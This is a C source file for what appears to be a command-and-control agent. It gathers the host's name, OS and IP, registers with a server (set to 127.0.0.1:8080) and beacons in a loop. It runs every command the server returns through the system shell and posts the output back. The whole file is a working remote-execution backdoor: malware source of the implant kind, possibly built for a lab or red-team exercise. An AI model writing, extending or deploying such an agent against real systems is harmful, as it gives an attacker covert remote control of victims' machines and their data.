#include <stdio.h>
#include<stdlib.h>
#include "cJSON.h"
#include <string.h>
#include <netdb.h>
#include <arpa/inet.h>
#include <curl/curl.h>
#include <uuid/uuid.h>
#include <sys/utsname.h>
#include <time.h>
#ifdef _WIN32
#include <windows.h>
#else
#include <unistd.h>
#include <sys/wait.h>
#endif


//  ------------------------------* Agent *------------------------------

struct AgentRegisterInfo {
    char *agentId;
    char *hostname;
    char *os;
    char *agentIP;
};

struct BeaconInfo {
    char *agentId;
    char *status;
};


struct Tasking {
   char **tasking;  // array of strings
  int count;       // number of strings
};

char* serialize_beacon(struct BeaconInfo b) {
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agentId", b.agentId);
    cJSON_AddStringToObject(root, "status", b.status);

    char *json_str = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);
    return json_str; // must free later

}


char* serialize_agent(struct AgentRegisterInfo a) {
    cJSON *root = cJSON_CreateObject();
    cJSON_AddStringToObject(root, "agentId", a.agentId);
    cJSON_AddStringToObject(root, "hostname", a.hostname);
    cJSON_AddStringToObject(root, "os", a.os);
    cJSON_AddStringToObject(root, "agentIP", a.agentIP);

    char *json_str = cJSON_PrintUnformatted(root);
    cJSON_Delete(root);
    return json_str; // must free later

}

//  ------------------------------* Tasking *------------------------------

struct Tasking deserialize_tasking(const char *json_str) {
    struct Tasking t;
    t.count = 0;
    t.tasking = NULL;

    // Parse JSON
    cJSON *root = cJSON_Parse(json_str);
    if (!root) {
        printf("Error parsing JSON\n");
        return t;
    }

    // Get "tasking" array
    cJSON *arr = cJSON_GetObjectItem(root, "tasking");
    if (!cJSON_IsArray(arr)) {
        printf("No tasking array found\n");
        cJSON_Delete(root);
        return t;
    }

    int size = cJSON_GetArraySize(arr);
    t.count = size;
    t.tasking = malloc((size_t)size * sizeof(char*));   
    for (int i = 0; i < size; i++) {
        cJSON *item = cJSON_GetArrayItem(arr, i);
        if (cJSON_IsString(item)) {
            t.tasking[i] = strdup(item->valuestring);
        }
    }

    cJSON_Delete(root);
    return t;
}



//  ------------------------------* Shell_exec *------------------------------

struct ExecResult {
    int code;       // exit code
    char *stdout_str;
    char *stderr_str;
};

// Cross-platform shell_exec equivalent
struct ExecResult shell_exec(const char *cmd) {
    struct ExecResult result = { -1, NULL, NULL };

#ifdef _WIN32
    // Windows: use cmd /C
    char full_cmd[1024];
    snprintf(full_cmd, sizeof(full_cmd), "cmd /C %s", cmd);

    FILE *pipe = _popen(full_cmd, "r");
    if (!pipe) {
        result.stderr_str = strdup("failed to run command");
        return result;
    }

    char buffer[128];
    size_t total = 0;
    result.stdout_str = malloc(1);
    result.stdout_str[0] = '\0';

    while (fgets(buffer, sizeof(buffer), pipe)) {
        size_t len = strlen(buffer);
        result.stdout_str = realloc(result.stdout_str, total + len + 1);
        memcpy(result.stdout_str + total, buffer, len + 1);
        total += len;
    }

    result.code = _pclose(pipe);

    if (!result.stderr_str) result.stderr_str = strdup(""); // no stderr capture here

#else
    // Unix: use sh -c with pipe for stdout/stderr separately
    int stdout_pipe[2], stderr_pipe[2];
    pipe(stdout_pipe);
    pipe(stderr_pipe);

    pid_t pid = fork();
    if (pid == 0) {
        // Child process
        dup2(stdout_pipe[1], STDOUT_FILENO);
        dup2(stderr_pipe[1], STDERR_FILENO);
        close(stdout_pipe[0]); close(stdout_pipe[1]);
        close(stderr_pipe[0]); close(stderr_pipe[1]);

        execl("/bin/sh", "sh", "-c", cmd, NULL);
        exit(127); // exec failed
    }

    // Parent process
    close(stdout_pipe[1]);
    close(stderr_pipe[1]);

    char buffer[128];
    size_t total_out = 0, total_err = 0;

    result.stdout_str = malloc(1); result.stdout_str[0] = '\0';
    result.stderr_str = malloc(1); result.stderr_str[0] = '\0';

    // Read stdout
    ssize_t n;
    while ((n = read(stdout_pipe[0], buffer, sizeof(buffer)-1)) > 0) {
        buffer[n] = '\0';
        result.stdout_str = realloc(result.stdout_str, total_out + n + 1);
        memcpy(result.stdout_str + total_out, buffer, n + 1);
        total_out += n;
    }

    // Read stderr
    while ((n = read(stderr_pipe[0], buffer, sizeof(buffer)-1)) > 0) {
        buffer[n] = '\0';
        result.stderr_str = realloc(result.stderr_str, total_err + n + 1);
        memcpy(result.stderr_str + total_err, buffer, n + 1);
        total_err += n;
    }

    close(stdout_pipe[0]);
    close(stderr_pipe[0]);

    int status;
    waitpid(pid, &status, 0);
    if (WIFEXITED(status)) {
        result.code = WEXITSTATUS(status);
    }
#endif

    return result;
}


//  ------------------------------* Detect IP *------------------------------

  
char* detect_ip() {
    static char ip[INET_ADDRSTRLEN]; // holds result
    char hostname[256];

    if (gethostname(hostname, sizeof(hostname)) != 0) {
   
        strcpy(ip, "0.0.0.0");
        return ip;
    }

    struct addrinfo hints, *info, *p;
    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;

    if (getaddrinfo(hostname, NULL, &hints, &info) != 0) {
       
        // If anything fails return 0.0.0.0
        strcpy(ip, "0.0.0.0");
        return ip;
    }

    // loop through results
    for (p = info; p != NULL; p = p->ai_next) {
        struct sockaddr_in *addr = (struct sockaddr_in *)p->ai_addr;
        if (inet_ntop(AF_INET, &addr->sin_addr, ip, sizeof(ip))) {
            freeaddrinfo(info);
            return ip; // Success
        }
    }

    // There is no garbage collector so we free resources 
    freeaddrinfo(info);
    strcpy(ip, "0.0.0.0"); 
    return ip;
}

//  ------------------------------* HTTP POST Helper *------------------------------

// Dynamically build the HTTP response string , since we don't know the size beforehand

struct MemoryChunk {
    char *data;
    size_t size;
};


// Accumulates the response body into a growing string

static size_t write_callback(void *ptr, size_t size, size_t nmemb, void *userdata) {
    size_t realsz = size * nmemb;
    struct MemoryChunk *mem = (struct MemoryChunk *)userdata;

    char *newbuf = realloc(mem->data, mem->size + realsz + 1);
    if (!newbuf) return 0; // out of memory -> abort
    mem->data = newbuf;
    memcpy(mem->data + mem->size, ptr, realsz);
    mem->size += realsz;
    mem->data[mem->size] = '\0';
    return realsz;
}


char *http_post_json(CURL *curl, const char *url, const char *json) {
    if (!curl || !url || !json) return NULL;

    struct MemoryChunk chunk;
    chunk.data = malloc(1);   // allocate initial empty buffer
    chunk.size = 0;

    CURLcode res;

    struct curl_slist *headers = NULL;
    headers = curl_slist_append(headers, "Content-Type: application/json");

    curl_easy_setopt(curl, CURLOPT_URL, url);
    curl_easy_setopt(curl, CURLOPT_HTTPHEADER, headers);
    curl_easy_setopt(curl, CURLOPT_POSTFIELDS, json);
    curl_easy_setopt(curl, CURLOPT_POSTFIELDSIZE, (long)strlen(json));

    curl_easy_setopt(curl, CURLOPT_WRITEFUNCTION, write_callback);
    curl_easy_setopt(curl, CURLOPT_WRITEDATA, (void *)&chunk);

    res = curl_easy_perform(curl);

    curl_slist_free_all(headers);

    if (res != CURLE_OK) {
        fprintf(stderr, "[agent] curl_easy_perform failed: %s\n",
                curl_easy_strerror(res));
        free(chunk.data);
        return NULL;
    }

    return chunk.data; // caller must free
}

//  ------------------------------* Generate UUID *------------------------------

char *generate_uuid() {
    uuid_t binuuid;
    uuid_generate_random(binuuid); 
    char *uuid_str = malloc(37);  // 36 chars + null
    uuid_unparse_lower(binuuid, uuid_str);

    return uuid_str; // caller must free()
}


//  ------------------------------* Get Hostname *------------------------------

char *get_hostname() {
    char buffer[256];
    if (gethostname(buffer, sizeof(buffer)) == 0) {
        return strdup(buffer); // duplicate into heap memory
    }
    return strdup("unknown");
}

//  ------------------------------* Get OS *------------------------------

char *get_os() {
    struct utsname sysinfo;
    if (uname(&sysinfo) == 0) {
        return strdup(sysinfo.sysname); // e.g. "Linux"
    }
    return strdup("unknown");
}


//  ------------------------------* Register Agent *------------------------------

int register_agent(CURL *curl, struct AgentRegisterInfo info, const char *base_url) {
    char register_url[512];
    snprintf(register_url, sizeof(register_url), "%s/agent/register", base_url);

    int tries = 0;
    while (1) {
        char *json = serialize_agent(info);
        char *resp = http_post_json(curl, register_url, json);

        if (resp) {
            printf("[*] Response: %s\n", resp);
            // assume success if response contains "ok"
            if (strstr(resp, "ok")) {
                printf("[*] Registered: id=%s\n", info.agentId);
                free(resp);
                free(json);
                return 1; // success
            } else {
                fprintf(stderr, "[!] Register HTTP response invalid: %s\n", resp);
            }
            free(resp);
        } else {
            fprintf(stderr, "[!] Register error (no response)\n");
        }

        free(json);

        tries++;
        if (tries > 5) {
            fprintf(stderr, "[!] Register failed after retries, exiting.\n");
            return 0; // failed
        }

        sleep(2); // retry delay
    }
}





char *http_post_json(CURL *curl, const char *url, const char *json);
char *serialize_beacon(struct BeaconInfo beacon);
struct Tasking deserialize_tasking(const char *json);
struct ExecResult shell_exec(const char *cmd);



int main() {
    

  struct AgentRegisterInfo info;

    info.agentId = generate_uuid();
    info.hostname = get_hostname();
    info.os = get_os();
    info.agentIP = detect_ip();

    printf("Agent Info:\n");
    printf("  ID: %s\n", info.agentId);
    printf("  Hostname: %s\n", info.hostname);
    printf("  OS: %s\n", info.os);
    printf("  IP: %s\n", info.agentIP);

    // test exec
    struct ExecResult r = shell_exec("ls -l /");
    printf("Exit code: %d\n", r.code);
    printf("STDOUT:\n%s\n", r.stdout_str);
    printf("STDERR:\n%s\n", r.stderr_str);
    free(r.stdout_str);
    free(r.stderr_str);

    // ---- Init curl once ----
    if (curl_global_init(CURL_GLOBAL_DEFAULT) != 0) {
        fprintf(stderr, "curl_global_init failed!\n");
        return 1;
    }

    CURL *curl = curl_easy_init();
    if (!curl) {
        fprintf(stderr, "Failed to initialize curl\n");
        curl_global_cleanup();
        return 1;
    }

    // ---- Register agent ----
    const char *base_url   = "http://127.0.0.1:8080"; 
    const char *beacon_url = "http://127.0.0.1:8080/beacon";
    const char *result_url = "http://127.0.0.1:8080/result";

    register_agent(curl, info, base_url);

    // ---- Beacon loop ----
    while (1) {
        struct BeaconInfo beacon = { info.agentId, "idle" };
        char *beacon_json = serialize_beacon(beacon);

        char *resp = http_post_json(curl, beacon_url, beacon_json);
        free(beacon_json);

        if (resp) {
            struct Tasking t = deserialize_tasking(resp);
            free(resp);

            for (int i = 0; i < t.count; i++) {
                struct ExecResult r = shell_exec(t.tasking[i]);

                cJSON *res_root = cJSON_CreateObject();
                cJSON_AddStringToObject(res_root, "agentId", info.agentId);

                char buf[4096];
                snprintf(buf, sizeof(buf),
                         "exit=%d\nstdout:\n%s\nstderr:\n%s",
                         r.code, r.stdout_str, r.stderr_str);
                cJSON_AddStringToObject(res_root, "output", buf);

                char *res_json = cJSON_PrintUnformatted(res_root);
                cJSON_Delete(res_root);

                http_post_json(curl, result_url, res_json);

                free(res_json);
                free(r.stdout_str);
                free(r.stderr_str);
            }

            for (int i = 0; i < t.count; i++) free(t.tasking[i]);
            free(t.tasking);
        } else {
            fprintf(stderr, "[agent] Beacon POST failed!\n");
        }

        sleep(5); 
    }


    curl_easy_cleanup(curl);
    curl_global_cleanup();

    free(info.agentId);
    free(info.hostname);
    free(info.os);

    return 0;

}




